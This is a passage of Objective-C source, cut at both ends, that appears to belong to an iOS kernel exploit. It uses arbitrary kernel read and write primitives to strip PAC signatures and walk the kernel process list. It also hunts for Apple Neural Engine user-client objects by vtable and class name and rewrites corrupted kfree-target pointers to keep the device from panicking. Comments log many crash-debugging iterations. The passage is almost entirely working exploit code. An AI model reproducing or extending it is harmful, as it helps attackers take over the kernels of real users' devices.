    if (gRouteBRecVal3N < 32) gRouteBRecVal3[gRouteBRecVal3N++] = v;
}
static void RouteBCollectRecVal(uint64_t v) {
    uint64_t c = RouteBStripPAC(v);
    if (!RouteBPointerPlausible(c)) return;
    uint64_t band = (c >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecValN; i += 1)
        if (gRouteBRecVal[i] == c) return;
    if (gRouteBRecValN < 32) gRouteBRecVal[gRouteBRecValN++] = c;
}
// beta147: the record array's raw heap objects (cobj+0x618/0x678/0x698/
// 0x6d8/0x738/0x758/0x7b8... = the 0xfe1f44 band in chain-0723; the
// record's OWN zone -- the program-load heap). Dedup'd by the caller.
static uint64_t gRouteBRecHeap2[32];
static NSUInteger gRouteBRecHeap2N = 0;
static void RouteBCollectRecHeap2(uint64_t v) {
    if (!RouteBPointerPlausible(v)) return;
    uint64_t band = (v >> 32) & 0xffff;
    if (band < 0xfd00 || band > 0xfeff) return;
    for (NSUInteger i = 0; i < gRouteBRecHeap2N; i += 1)
        if (gRouteBRecHeap2[i] == v) return;
    if (gRouteBRecHeap2N < 32) gRouteBRecHeap2[gRouteBRecHeap2N++] = v;
}
static const size_t   kRouteBResScanEnd      = 0x80;    /* resource field scan window */
static const NSUInteger kRouteBMaxNodes      = 2500;
static const NSUInteger kRouteBMaxRepairs    = 64;
static const NSTimeInterval kRouteBPassBudgetSeconds = 22.0;

static uint64_t RouteBStripPAC(uint64_t value) {
    uint64_t low = value & 0x0000ffffffffffffULL;
    if (low & (1ULL << 47)) low |= 0xffff000000000000ULL;
    // beta102 (chain-221521): PAC-signed payloads in this build can LOSE
    // bit47 -- the node-walk slots (0x00007e00399b61ac) and half the
    // container record values (0x44b37e30b0096520) come back with band
    // 0x7d..0x7f and bit47 clear, so the old sign-extension missed them
    // and every gate (IsKernelVA/PointerPlausible) rejected the REAL
    // pointers. Restore bit47 + top-16 for band16 in [0x7d00,0x7fff]
    // (canonical kernel/heap band 0xfd00..0xffff after the fix). Data
    // that isn't a pointer (counters, fileoff encodings) has small
    // band16 and is untouched; everything is re-gated downstream.
    else {
        uint64_t band16 = (low >> 32) & 0xffffULL;
        if (band16 >= 0x7d00ULL && band16 <= 0x7fffULL)
            low |= 0xffff800000000000ULL;
    }
    return low;
}

static BOOL RouteBIsKernelVA(uint64_t value) {
    if ((value & 0xffff000000000000ULL) != 0xffff000000000000ULL) return NO;
    if ((value & 0x0000ffffffffffffULL) != 0) return YES;
    return NO;
}

// Law 2 (panic 162944): a torn/PAC-garbage next pointer
// (0xffffe0eb00190200) passed the top-16-bits check, the carrier read
// hung on it, and the ~26 s teardown fuse panicked inside
// copy_validate_kernel_addr. Every pointer the carrier follows must also
// sit in the platform kernel/heap band: bits 32-47 in [0xfd00, 0xfeff]
// (image 0xfe00..0xfe49, heap observed up to 0xfe3a).
// beta97: the ANE kext's vtable region. Kernelcache RE: the ctor @0x8d7dfcc
// stores signed vtables 0x8024160/0x80247e0; the runtime dump (beta96)
// confirms slide+0x8024000..0x8024900 holds PAC-signed vtable entries and
// the gMetaClass refs (0xb7cc5e8 = ANEClientHintsUserClient, 0xb7cc5c0 =
// ANEClientHints). Any object whose first word points INTO this region is
// an ANE kext object -- the task scan's old heads (0x8024208/0x8023c18)
// were the wrong tables, which is why the 2-hop dive missed.
static BOOL RouteBANEVtableRegion(uint64_t v, uint64_t slide) {
    uint64_t s = RouteBStripPAC(v);
    return s >= slide + 0xfffffe0008024000ULL &&
           s <  slide + 0xfffffe0008024900ULL;
}

static BOOL RouteBPointerPlausible(uint64_t value) {
    if (!RouteBIsKernelVA(value)) return NO;
    uint64_t band = (value >> 32) & 0xffffULL;
    if (band < 0xfd00 || band > 0xfeff) return NO;
    // Law 4 (panic 170655): a tagged/unaligned pointer (0x...cff9) made
    // the 8-byte carrier read straddle a 1024 B zone object boundary and
    // trip zalloc's bound check. Every dereferenced pointer must be
    // 8-byte aligned.
    return (value & 0x7ULL) == 0;
}

static BOOL RouteBVtableHit(uint64_t storedVptr, uint64_t expectedLinkVA,
                            uint64_t slide) {
    /* beta70: stored vptrs are PAC-signed, so strip the PAC; beta72: the
       constants are LINK VAs, but stored vptrs are RUNTIME VAs -- add the
       slide. */
    return RouteBStripPAC(storedVptr) == slide + expectedLinkVA;
}

// beta119: WATCHDOG DEBUG GLOBALS. The freeze is a per-boot lottery
// (window+0/11/21 ms/never) that stalls BOTH the path and the log worker
// on their next syscall -- kernel I/O side. The path can't outrun it, so
// catch it in the act: every carrier read stamps routeBDbgAddr/Seq, every
// crumb stamps routeBDbgPhase, and a watchdog thread snapshots them to
// Documents/routeB-dbg.log every 2 ms. On a freeze the dbg file shows the
// exact stall address and whether the seq was still advancing (read stall)
// or frozen (emit/malloc stall). No fsync: the autorun loop's poll pulls
// read the PAGE CACHE well inside the +24 s panic window.
volatile uint64_t routeBDbgAddr = 0;
volatile uint64_t routeBDbgSeq  = 0;
volatile uint64_t routeBDbgPhase = 0;
static pthread_t routeBDbgTidG;
static int routeBDbgFd = -1;

static void *routeBDbgThread(void *arg);

static void routeBDbgOpenFd(void) {
    if (routeBDbgFd >= 0) return;
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *p = [docs stringByAppendingPathComponent:@"routeB-dbg.log"];
    // beta125: O_APPEND + session marker. beta124 proved the writes land
    // (dsize=1174+, dino stable, nlink=1) yet the PULLED file was 0 bytes:
    // the next session's O_TRUNC open wiped the evidence before the pull.
    routeBDbgFd = open(p.fileSystemRepresentation,
                       O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (routeBDbgFd >= 0) {
        struct timeval tv;
        gettimeofday(&tv, NULL);
        char mbuf[64];
        int mn = snprintf(mbuf, sizeof(mbuf),
            "=== session %llu:%02llu:%02llu.%03ld ===\n",
            (unsigned long long)((tv.tv_sec + 2209161600ULL) % 86400) / 3600,
            (unsigned long long)((tv.tv_sec + 2209161600ULL) % 3600) / 60,
            (unsigned long long)(tv.tv_sec + 2209161600ULL) % 60,
            (long)(tv.tv_usec / 1000));
        if (mn > 0) { ssize_t o = 0;
            while (o < mn) o += write(routeBDbgFd, mbuf + o, (size_t)mn - (size_t)o); }
    }
}

static void routeBDbgStart(void) {
    // beta123: open only -- the watchdog thread is RETIRED (two writers
    // on one fd, and it never wrote a line in two runs). The path thread
    // is the only writer now.
    routeBDbgOpenFd();
}

volatile long routeBDbgWr = 0;    // beta123: last write() return
volatile int  routeBDbgErrn = 0;  // beta123: errno after it

// beta120: unconditional heartbeat every 50 ms (proves the watchdog is
// ALIVE even when seq/phase stop changing) + change lines, fsync every 32
// heartbeats for reboot durability.
static void *routeBDbgThread(void *arg) {
    (void)arg;
    uint64_t lastSeq = 0, lastPhase = 0;
    uint64_t tick = 0;
    for (;;) {
        usleep(50000);
        tick += 1;
        uint64_t s = routeBDbgSeq, p = routeBDbgPhase, a = routeBDbgAddr;
        int fd = routeBDbgFd;
        if (fd < 0) continue;
        char buf[160];
        int n;
        int changed = (s != lastSeq || p != lastPhase);
        if (changed) { lastSeq = s; lastPhase = p; }
        if (changed || (tick % 4) == 0) {
            n = snprintf(buf, sizeof(buf),
                         "%s tick=%llu seq=%llu phase=%llu addr=%#llx\n",
                         changed ? "dbg" : "hb",
                         (unsigned long long)tick,
                         (unsigned long long)s,
                         (unsigned long long)p,
                         (unsigned long long)a);
            ssize_t off = 0;
            while (off < n)
                off += write(fd, buf + off, (size_t)n - (size_t)off);
            if ((tick % 32) == 0) fsync(fd);
        }
    }
    return NULL;
}

// beta121: the PATH thread writes its own evidence. The watchdog thread
// never wrote a line in two runs (beta119/120: routeB-dbg.log stayed 0
// bytes with the fd pre-opened and heartbeats unconditional -- pthread_create
// from this context or the thread's first write() wedged). Every 64th read
// now raw-writes a 16-byte line from the path thread itself (no fsync; the
// loop's poll pulls read the page cache inside the +24 s panic window).
static void routeBDbgWriteR(void) {
    // beta122: LAZY OPEN, the sidecar's proven pattern. beta121's
    // path-start open (routeBDbgOpenFd via pthread_once) left routeBDbgFd
    // -1 (chain-0313: 0-byte dbg file despite seq>1100 and the path
    // cruising past every 64-read boundary). Open on first use here.
    if (routeBDbgFd < 0) {
        NSString *docs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *p = [docs stringByAppendingPathComponent:@"routeB-dbg.log"];
        routeBDbgFd = open(p.fileSystemRepresentation,
                           O_WRONLY | O_CREAT | O_APPEND, 0644);
    }
    if (routeBDbgFd < 0) return;
    char buf[64];
    int n = snprintf(buf, sizeof(buf), "R seq=%llu addr=%#llx\n",
                     (unsigned long long)routeBDbgSeq,
                     (unsigned long long)routeBDbgAddr);
    if (n <= 0) return;
    ssize_t off = 0;
    while (off < n) {
        ssize_t r = write(routeBDbgFd, buf + off, (size_t)n - (size_t)off);
        routeBDbgWr = r;
        routeBDbgErrn = r < 0 ? errno : 0;
        if (r <= 0) break;
        off += r;
    }
    // beta134: FSYNC every 128th write (the pull is disk-level; a
    // page-cache-only file pulls 0 bytes). Loss window <= 128 reads;
    // 3x fewer fsyncs = 3x less path slowdown.
    if ((routeBDbgSeq & 127) == 0) fsync(routeBDbgFd);
}

- (BOOL)routeBReadQword:(uint64_t)address value:(uint64_t *)out {
    uint64_t word = 0;
    routeBDbgAddr = address;
    routeBDbgSeq += 1;
    // beta127: EVERY read writes a line (write() to page cache is ~2us;
    // fsync every 32nd).
    routeBDbgWriteR();
    // beta129: read-milestone crumb every 512 reads. Chain-0410: the
    // path did 8.6k reads (seq 2662 -> 11264+) after the chase-done
    // crumb with NO crumb in between -- heap-scan and XTASK are both
    // !chaseSlots-guarded, so the mystery 8.6k reads are in some other
    // crumb-less stretch. Milestones map it.
    if ((routeBDbgSeq % 512) == 0) {
        [self routeBCrumb:[NSString stringWithFormat:
            @"ROUTE-B R-milestone seq=%llu addr=%@",
            (unsigned long long)routeBDbgSeq, KRWHex64(address)]];
    }
    if (![self readAtAddress:address output:&word size:sizeof(word)
                       error:NULL]) {
        return NO;
    }
    *out = word;
    return YES;
}

- (uint64_t)routeBReadStrip:(uint64_t)address {
    uint64_t word = 0;
    if (![self routeBReadQword:address value:&word]) return 0;
    return RouteBStripPAC(word);
}

// beta83 breadcrumb: emit + immediate F_FULLFSYNC. Panic 181007 proved the
// 50 ms fsync cadence is not enough -- it only fires on a line WRITE, so a
// pass that hangs on a carrier read loses every line since the last synced
// write (the whole Route-B pass vanished from media). Crumbs mark phase
// boundaries and walk progress; the last crumb on media pinpoints the stall.
- (void)routeBCrumb:(NSString *)line {
    routeBDbgPhase += 1;
    [self emit:line];
    log_force_flush();
    // beta114: PATH-OWNED CRASH-DURABLE SIDECAR. The worker-wedge forensics
    // (chains 010424/011604/012941/014136/015446: hb tick stops at the
    // freeze instant, queue empty, path silent) prove the WORKER wedges on
    // a stuck flush/fsync -- but the path's queue drops when full and its
    // reads are DONTWAIT, so NOTHING on the path can block: the path was
    // very likely COMPLETING every run, invisibly, into a queue nobody
    // drains. Each crumb now also goes straight to Documents/routeB-final.log
    // via raw write()+fsync() on a path-owned fd -- no stdio, no queue,
    // no worker, no log_mutex. If the path completes, the DONE crumb's
    // fsync persists the whole file; if a crumb fsync wedges, the path
    // freezes AT that crumb with its bytes already in the page cache.
    static int finalFd = -1;
    if (finalFd < 0) {
        NSString *docs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *p = [docs stringByAppendingPathComponent:@"routeB-final.log"];
        finalFd = open(p.fileSystemRepresentation,
                       O_WRONLY | O_CREAT | O_APPEND, 0644);
    }
    if (finalFd >= 0) {
        struct timeval tv;
        gettimeofday(&tv, NULL);
        // beta124: fstat the dbg fd -- write() returns 35/er=0 yet the
        // device file stays 0 bytes. st_size/st_ino/nlink tell us whether
        // the fd points at the real file, an orphaned inode (fd reuse after
        // a close/unlink), or a page cache nobody can see.
        long long dsize = -1;
        unsigned long long dino = 0;
        int dnlink = 0;
        if (routeBDbgFd >= 0) {
            struct stat st;
            if (fstat(routeBDbgFd, &st) == 0) {
                dsize = (long long)st.st_size;
                dino = (unsigned long long)st.st_ino;
                dnlink = (int)st.st_nlink;
            }
        }
        // beta120: the crumb line carries the path's read seq/last address
        // -- at the freeze crumb this names the last successful read.
        NSString *stamped = [NSString stringWithFormat:@"[%02llu:%02llu:%02llu.%03ld] seq=%llu addr=%#llx dbgfd=%d wr=%ld er=%d dsize=%lld dino=%llu dnl=%d %s\n",
            (unsigned long long)((tv.tv_sec + 2209161600ULL) % 86400) / 3600,
            (unsigned long long)((tv.tv_sec + 2209161600ULL) % 3600) / 60,
            (unsigned long long)(tv.tv_sec + 2209161600ULL) % 60,
            (long)(tv.tv_usec / 1000),
            (unsigned long long)routeBDbgSeq,
            (unsigned long long)routeBDbgAddr, routeBDbgFd,
            routeBDbgWr, routeBDbgErrn, dsize, dino, dnlink,
            line.UTF8String];
        const char *b = stamped.UTF8String;
        ssize_t off = 0;
        while (off < (ssize_t)strlen(b))
            off += write(finalFd, b + off, strlen(b) - (size_t)off);
        fsync(finalFd);
    }
}

// Law-2 gated list advance: read entry->p_list.next, strip, and only
// follow it if it is a plausible kernel/heap pointer; otherwise bail the
// walk with a breadcrumb instead of hanging the carrier on garbage
// (panic 162944).
// Law-6 tolerant strip read: the target may be a freed/never-committed
// zone object whose first qword trips zalloc's bound check or hangs the
// carrier (panics 172525/173806: "size 0 in zone []"). Only used for
// candidate pointers already known to be band-plausible and within
// +-256 MB of a trusted base.
- (uint64_t)routeBReadStripTolerant:(uint64_t)address anchor:(uint64_t)base {
    int64_t delta = (int64_t)address - (int64_t)base;
    if (delta < -(1LL << 28) || delta > (1LL << 28)) return 0;
    return [self routeBReadStrip:address];
}

- (uint64_t)routeBNextProc:(uint64_t)entry head:(uint64_t)head tag:(NSString *)tag {
    uint64_t raw = 0;
    [self routeBReadQword:entry + kRouteBProcListOff value:&raw];
    uint64_t next = RouteBStripPAC(raw);
    if (!next || next == entry) return 0;
    // Law 5 (panics 123400 + 171810): a band-plausible but UNMAPPED
    // next pointer (far 0xfffffe15d700f800, band fe15 -- a hole) passed
    // the plausibility gate, the carrier read hung on it, and the ~26 s
    // fuse panicked the copyio path. Procs live in one zone neighbourhood:
    // the next pointer must be within +-256 MB of the entry (a 28-bit
    // bucket was too tight -- beta80 bailed on a legit 107 MB jump).
    int64_t delta = (int64_t)next - (int64_t)entry;
    if (!RouteBPointerPlausible(next) || delta < -(1LL << 28) ||
        delta > (1LL << 28)) {
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ BAIL implausible next raw=%@ at proc=%@",
            tag, KRWHex64(raw), KRWHex64(entry)]];
        return 0;
    }
    return next;
}

// beta75: bounded depth-first object-graph walk from the aned proc.
// The task-window sweep (0..0x200) and the depth-2 BFS found zero C++
// vptrs and zero ANE* class names -- the ANE objects hang off the IOKit
// per-task structures (itksel/io_table), 2-3 hops out. DFS: every
// plausible pointer is followed (window 0x80, root window 0x400), each
// visited object gets (a) a vtable-zone check on +0/+0x18 against
// slide+0x801f000..0x8026000 and (b) an isa-chain class-name check for
// "ANE*". Visited set + 15 s budget cap the walk.
typedef struct {
    uint64_t *objs;
    NSUInteger count;
    NSUInteger cap;
} RouteBVisited;

- (uint64_t)routeBDFS:(uint64_t)obj depth:(NSUInteger)depth
             visited:(RouteBVisited *)vis budget:(uint64_t)budgetStart
                 tag:(NSString *)tag {
    if (!RouteBPointerPlausible(obj) || depth > 4) return 0;
    for (NSUInteger i = 0; i < vis->count; i += 1)
        if (vis->objs[i] == obj) return 0;
    if (vis->count >= vis->cap) return 0;
    vis->objs[vis->count] = obj;
    vis->count += 1;

    uint64_t w0 = 0, w18 = 0;
    [self routeBReadQword:obj value:&w0];
    [self routeBReadQword:obj + 0x18 value:&w18];
    for (int half = 0; half < 2; half += 1) {
        uint64_t stored = half ? w18 : w0;
        uint64_t s = RouteBStripPAC(stored);
        if (s >= self.slide + 0x801f000 && s <= self.slide + 0x8026000) {
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ DFS VTABLE-ZONE obj=%@ depth=%lu v=%@",
                tag, KRWHex64(obj), (unsigned long)depth, KRWHex64(stored)]];
            return obj;
        }
    }
    uint64_t isa = RouteBStripPAC(w0);
    if (RouteBPointerPlausible(isa)) {
        uint64_t namePtr = [self routeBReadStrip:isa + 0x8];
        if (RouteBPointerPlausible(namePtr)) {
            uint64_t n0 = 0, n1 = 0;
            [self routeBReadQword:namePtr value:&n0];
            [self routeBReadQword:namePtr + 8 value:&n1];
            char name[17];
            memcpy(name, &n0, 8);
            memcpy(name + 8, &n1, 8);
            name[16] = 0;
            BOOL printable = YES;
            for (int i = 0; i < 16 && name[i]; i += 1)
                if (name[i] < 0x20 || name[i] > 0x7e) { printable = NO; break; }
            if (printable && name[0]) {
                if (vis->count <= 300) {
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ DFS name obj=%@ d=%lu '%s'",
                        tag, KRWHex64(obj), (unsigned long)depth, name]];
                }
                if (((uint32_t)n0 & 0x00ffffffu) == 0x00454e41u) {
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ DFS HIT obj=%@ depth=%lu class='%s'",
                        tag, KRWHex64(obj), (unsigned long)depth, name]];
                    return obj;
                }
            }
        }
    }
    if (depth >= 4) return 0;
    // beta82: 15 s -> 4 s. Depth-4 DFS from anedProc was proven
    // exhausted (1312 objects, zero ANE vptrs/names); it stays as a
    // bounded last resort, not a fuse-eater.
    if ((depth & 63) == 0 &&
        BulkElapsedMilliseconds(budgetStart) > 4000) {
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ DFS budget exhausted (visited=%lu)",
            tag, (unsigned long)vis->count]];
        return 0;
    }
    NSUInteger win = depth == 0 ? 0x400 : 0x100;
    for (NSUInteger off = 0; off <= win; off += 8) {
        uint64_t child = [self routeBReadStripTolerant:obj + off anchor:obj];
        uint64_t hit = [self routeBDFS:child depth:depth + 1
                              visited:vis budget:budgetStart tag:tag];
        if (hit) return hit;
    }
    return 0;
}

// Scan one task's field window for an ANE user client. Returns the user
// client object VA, or 0.
- (uint64_t)routeBScanTaskForANEClient:(uint64_t)task
                                   tag:(NSString *)tag
                               verbose:(BOOL)verbose {
    // beta71: ground-truth dump of the task window. The 16:13 run found
    // aned (p_comm +0x558, p_task +0x18 PAC'd, p_pid +0x20 low) but the
    // vtable scan missed -- we need the raw candidate pointers and their
    // first words to nail the vptr encoding (link VA vs slide-relative
    // vs MetaClass+0x10 convention).
    NSUInteger candDumped = 0;
    NSUInteger nameDumped = 0;
    if (verbose) {
        for (NSUInteger off = 0; off <= 0x40; off += 8) {
            uint64_t word = 0;
            [self routeBReadQword:task + off value:&word];
            if (word)
                [self emit:[NSString stringWithFormat:@"ROUTE-B %@ task raw +0x%03zx=%@",
                    tag, off, KRWHex64(word)]];
        }
    }
    for (NSUInteger off = 0; off <= 0x200; off += 8) {
        uint64_t ptr = [self routeBReadStripTolerant:task + off anchor:task];
        if (!RouteBPointerPlausible(ptr)) continue;
        uint64_t v0 = 0, v18 = 0;
        [self routeBReadQword:ptr value:&v0];
        [self routeBReadQword:ptr + 0x18 value:&v18];
        if (verbose && candDumped < 1200) {
            candDumped += 1;
            [self emit:[NSString stringWithFormat:@"ROUTE-B %@ task cand +0x%03zx=%@ v0=%@ v18=%@",
                tag, off, KRWHex64(ptr), KRWHex64(v0), KRWHex64(v18)]];
        }
        if (RouteBVtableHit(v0, kRouteBVtableHintsUC, self.slide) ||
            RouteBVtableHit(v0, kRouteBVtableHints, self.slide) ||
            RouteBVtableHit(v18, kRouteBVtableHintsUC, self.slide) ||
            RouteBVtableHit(v18, kRouteBVtableHints, self.slide) ||
            RouteBANEVtableRegion(v0, self.slide) ||
            RouteBANEVtableRegion(v18, self.slide)) {
            [self emit:[NSString stringWithFormat:
                @"ROUTE-B %@ task-scan HIT task=%@ off=0x%02zx uc=%@",
                tag, KRWHex64(task), off, KRWHex64(ptr)]];
            return ptr;
        }
        // beta73: isa-chain class-name verification. The object's first
        // word is a PAC-signed pointer to its OSMetaClass; MetaClass+0x8
        // is the class-name C string. symbols.json confirms the ANE
        // vtables/MetaClasses exist on 24B156 (ANEClientHints
        // 0x8023c08, ANEClientHintsUserClient 0x80241f8,
        // gMetaClass instances at 0xb7cc5xx). Any class whose name
        // starts with "ANE" is a hit.
        uint64_t isa = RouteBStripPAC(v0);
        if (RouteBPointerPlausible(isa)) {
            uint64_t namePtr = [self routeBReadStrip:isa + 0x8];
            if (RouteBPointerPlausible(namePtr)) {
                uint64_t w0 = 0, w1 = 0;
                [self routeBReadQword:namePtr value:&w0];
                [self routeBReadQword:namePtr + 8 value:&w1];
                char name[17];
                memcpy(name, &w0, 8);
                memcpy(name + 8, &w1, 8);
                name[16] = 0;
                BOOL printable = YES;
                for (int i = 0; i < 16 && name[i]; i += 1) {
                    if (name[i] < 0x20 || name[i] > 0x7e) { printable = NO; break; }
                }
                if (printable && name[0] && verbose && nameDumped < 600) {
                    nameDumped += 1;
                    [self emit:[NSString stringWithFormat:@"ROUTE-B %@ task name +0x%03zx=%@ isa=%@ '%s'",
                        tag, off, KRWHex64(ptr), KRWHex64(isa), name]];
                }
                if (printable && ((uint32_t)w0 & 0x00ffffffu) == 0x00454e41u) {
                    // little-endian "ANE"
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ task-scan HIT task=%@ off=0x%02zx uc=%@ class='%s'",
                        tag, KRWHex64(task), off, KRWHex64(ptr), name]];
                    return ptr;
                }
            }
        }
        // beta86: 2-hop dive. The ANE user client hangs off the IOKit
        // per-task structures 2-3 hops out -- io_table entries point at
        // per-client objects whose own windows hold the next hop. Check
        // each plausible child of the candidate (~300 reads/cand).
        for (NSUInteger coff = 0x08; coff <= 0x180; coff += 8) {
            uint64_t child =
                [self routeBReadStripTolerant:ptr + coff anchor:ptr];
            if (!RouteBPointerPlausible(child) || child == ptr) continue;
            uint64_t hit = [self routeBCheckANEObject:child tag:tag];
            if (hit) {
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ task-scan 2HIT task=%@ cand=+0x%03zx "
                    "child=+0x%03zx uc=%@", tag, KRWHex64(task), off, coff,
                    KRWHex64(hit)]];
                return hit;
            }
        }
    }
    return 0;
}

// beta86: single-object ANE check -- vtable-zone hit at +0/+0x18, or an
// isa-chain class name starting with "ANE". Returns obj on hit, else 0.
- (uint64_t)routeBCheckANEObject:(uint64_t)obj tag:(NSString *)tag {
    uint64_t w0 = 0, w18 = 0;
    [self routeBReadQword:obj value:&w0];
    [self routeBReadQword:obj + 0x18 value:&w18];
    if (RouteBVtableHit(w0, kRouteBVtableHintsUC, self.slide) ||
        RouteBVtableHit(w0, kRouteBVtableHints, self.slide) ||
        RouteBVtableHit(w18, kRouteBVtableHintsUC, self.slide) ||
        RouteBVtableHit(w18, kRouteBVtableHints, self.slide)) {
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ obj HIT obj=%@ v0=%@ v18=%@", tag,
            KRWHex64(obj), KRWHex64(w0), KRWHex64(w18)]];
        return obj;
    }
    // beta97: vtable-region gate.
    if (RouteBANEVtableRegion(w0, self.slide) ||
        RouteBANEVtableRegion(w18, self.slide)) {
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ obj VT-REG HIT obj=%@ v0=%@ v18=%@", tag,
            KRWHex64(obj), KRWHex64(w0), KRWHex64(w18)]];
        return obj;
    }
    uint64_t isa = RouteBStripPAC(w0);
    if (RouteBPointerPlausible(isa)) {
        uint64_t namePtr = [self routeBReadStrip:isa + 0x8];
        if (RouteBPointerPlausible(namePtr)) {
            uint64_t n0 = 0, n1 = 0;
            [self routeBReadQword:namePtr value:&n0];
            [self routeBReadQword:namePtr + 8 value:&n1];
            char name[17];
            memcpy(name, &n0, 8);
            memcpy(name + 8, &n1, 8);
            name[16] = 0;
            BOOL printable = YES;
            for (int i = 0; i < 16 && name[i]; i += 1) {
                if (name[i] < 0x20 || name[i] > 0x7e) { printable = NO; break; }
            }
            if (printable && name[0]) {
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B %@ obj name obj=%@ isa=%@ '%s'", tag,
                    KRWHex64(obj), KRWHex64(isa), name]];
                if (((uint32_t)n0 & 0x00ffffffu) == 0x00454e41u) {
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ obj HIT obj=%@ class='%s'", tag,
                        KRWHex64(obj), name]];
                    return obj;
                }
            }
        }
    }
    return 0;
}

// beta84: baked-slot scan + repair for ONE program resource, shared by the
// node walk and the Route-A window chase. Finds qwords inside the SMEAR
// window VA band (the kfree target baked at LOAD time) and rewrites them
// to the resource's own VA.
typedef struct {
    NSUInteger bandHits;
    NSUInteger repairs;
    uint64_t firstBaked;
    NSUInteger firstBakedOff;
} RouteBRepairStats;

- (void)routeBScanResource:(uint64_t)resource tag:(NSString *)tag
                startTicks:(uint64_t)startTicks
               deadlineMs:(NSUInteger)deadlineMs
                     stats:(RouteBRepairStats *)st {
    uint64_t windowLo = self.slide + 0xfffffe000b887000ULL;
    uint64_t windowHi = self.slide + 0xfffffe000b888000ULL;
    for (size_t off = 0; off < kRouteBResScanEnd; off += 8) {
        uint64_t word = 0;
        [self routeBReadQword:resource + off value:&word];
        uint64_t stripped = RouteBStripPAC(word);
        if (stripped >= windowLo && stripped <= windowHi) {
            st->bandHits += 1;
            if (!st->firstBaked) {
                st->firstBaked = word; st->firstBakedOff = off;
            }
            if (st->repairs < kRouteBMaxRepairs &&
                BulkElapsedMilliseconds(startTicks) < deadlineMs) {
                NSError *werr = nil;
                if ([self write64ExactAtAddress:resource + off
                                          value:resource
                                          error:&werr]) {
                    st->repairs += 1;
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ REPAIR res=%@ +0x%02zx "
                        "%@ -> res (n=%lu)", tag,
                        KRWHex64(resource), off,
                        KRWHex64(word),
                        (unsigned long)st->repairs]];
                } else {
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ REPAIR-FAIL res=%@ +0x%02zx: %@",
                        tag, KRWHex64(resource), off,
                        werr.localizedDescription ?: @"?"]];
                }
            }
        }
    }
}

- (void)krwRouteBDisarmPassWithTag:(NSString *)tag {
    if (_target.hwxCPUSubtype != 5) {
        [self emit:[NSString stringWithFormat:
            @"ROUTE-B %@ skip (subtype %u)", tag, _target.hwxCPUSubtype]];
        return;
    }
    uint64_t passStart = mach_absolute_time();
    // beta119: start the watchdog.
    static pthread_once_t routeBDbgOnce = PTHREAD_ONCE_INIT;
    static pthread_t routeBDbgTid;
    pthread_once(&routeBDbgOnce, routeBDbgStart);
    (void)routeBDbgTid;
    // Runtime VA = slide + link VA (the slide is defined against the link
    // image origin: panic #24 window 0xb887300 + 0x323d0000 = 0x3dc57300;
    // krw_bulk.m resolves control pointers the same way).
    uint64_t slideVA = self.slide + kRouteBAllprocLinkVA;
    [self routeBCrumb:[NSString stringWithFormat:
        @"ROUTE-B %@ start slide=%@ allproc=%@", tag,
        KRWHex64(self.slide), KRWHex64(slideVA)]];

    // 1. allproc walk (beta70). Release 69 forensics: live.log + chain-log
    //    fsync accounting shows the 12:33 run produced ZERO ROUTE-B lines
    //    despite ~35 s of 50 ms fsyncs -- the hook likely never fired or
    //    died on the first read, and panic 123400 (corrupted kmsg pointer
    //    in the ipc_kmsg copy-in path, slide-rel pc 0x3bb0608) is the same
    //    fuse family as 122052. Two changes:
    //    (a) PID-BASED DISCOVERY: aned's pid comes from userspace
    //        (proc_listallpids + proc_pidpath -- both sandbox-safe), and
    //        the walk latches the proc whose p_pid matches. p_pid is
    //        located empirically: every 8-byte qword already read for the
    //        name scan also contributes its two int32 halves to a
    //        per-offset histogram of values in [2, 4096]; the offset with
    //        ~all entries is p_pid. No dependence on 24B156 p_comm/p_task.
    //    (b) BREADCRUMBS + RAW DUMPS so a panic cannot erase the evidence:
    //        head qwords and the first 8 entries are dumped before the
    //        main loop, and progress emits every 32 procs.
    static const uint32_t kRouteBAnedWord = 0x64656e61u;
    uint64_t head = slideVA;
    uint64_t entry = [self routeBReadStrip:head + kRouteBProcListOff];
    [self routeBCrumb:[NSString stringWithFormat:@"ROUTE-B %@ head=%@ entry=%@", tag,
        KRWHex64(head), KRWHex64(entry)]];
    for (NSUInteger off = 0; off <= 0x20; off += 8) {
        uint64_t word = 0;
        [self routeBReadQword:head + off value:&word];
        [self emit:[NSString stringWithFormat:@"ROUTE-B %@ head +0x%02zx=%@",
            tag, off, KRWHex64(word)]];
    }
    if (entry) {
        [self emit:@"ROUTE-B first-entry raw dump:"];
        for (NSUInteger off = 0; off <= 0x80; off += 8) {
            uint64_t word = 0;
            [self routeBReadQword:entry + off value:&word];
            if (word) {
                [self emit:[NSString stringWithFormat:
                    @"ROUTE-B entry0 +0x%03zx=%@", off, KRWHex64(word)]];
            }
        }
    }

    // Userspace aned pid discovery (sandbox-safe sysctls).
    NSMutableArray<NSNumber *> *anedPids = [NSMutableArray array];
    {
        int count = proc_listallpids(NULL, 0);
        if (count > 0) {
            pid_t *pids = malloc(sizeof(pid_t) * (size_t)count);
            int got = pids ? proc_listallpids(pids, sizeof(pid_t) * (size_t)count) : 0;
            for (int i = 0; i < got; i += 1) {
                char path[4096];
                if (proc_pidpath(pids[i], path, sizeof(path)) <= 0) continue;
                if (strstr(path, "ane")) {
                    [anedPids addObject:@(pids[i])];
                    [self emit:[NSString stringWithFormat:
                        @"ROUTE-B %@ userspace ane pid=%d path=%s",
                        tag, (int)pids[i], path]];
                }
            }
            free(pids);
        } else {
